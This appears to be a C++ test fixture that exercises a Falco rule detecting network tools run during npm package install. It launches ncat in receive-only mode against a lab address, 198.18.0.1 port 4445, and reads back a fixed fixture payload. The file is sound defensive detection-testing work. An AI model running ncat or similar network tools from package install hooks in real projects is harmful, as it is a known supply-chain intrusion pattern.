/*
 * TTP composite: npm_network_tool
 *
 * Rule under test
 *   Name:     Network Tool Executed During NPM Package Install
 *   Ruleset:  Falco rules, commit e822409d (falco-sandbox_rules.yaml)
 *   Fires on: Execution of a network tool inside a container that has an npm,
 *             yarn, pnpm or bun package manager among its process ancestors.
 *
 * Behavior
 *   1. Execute /usr/bin/ncat --recv-only 198.18.0.1 4445 and read the fixture
 *      payload it prints.
 *
 * Remarks
 *   The npm ancestry required by the rule is provided by the harness, which
 *   launches this binary through a local npm package lifecycle; the program
 *   itself only runs ncat. Relies on a fixture peer at 198.18.0.1:4445.
 */

#include "../internal/common.hpp"
#include "../internal/utility.h"
int main(int argc, char **argv) {
 if (!fixture_begin(argc,argv,"npm_network_tool")) return 0;
const char *args[] = {"/usr/bin/ncat", "--recv-only", "198.18.0.1", "4445", NULL};
launch_verified(args, "telemetry-lab-fixture\n", 0, NULL, NULL);
std::cout << "CASE_OK npm_network_tool\n";
return 0;
}
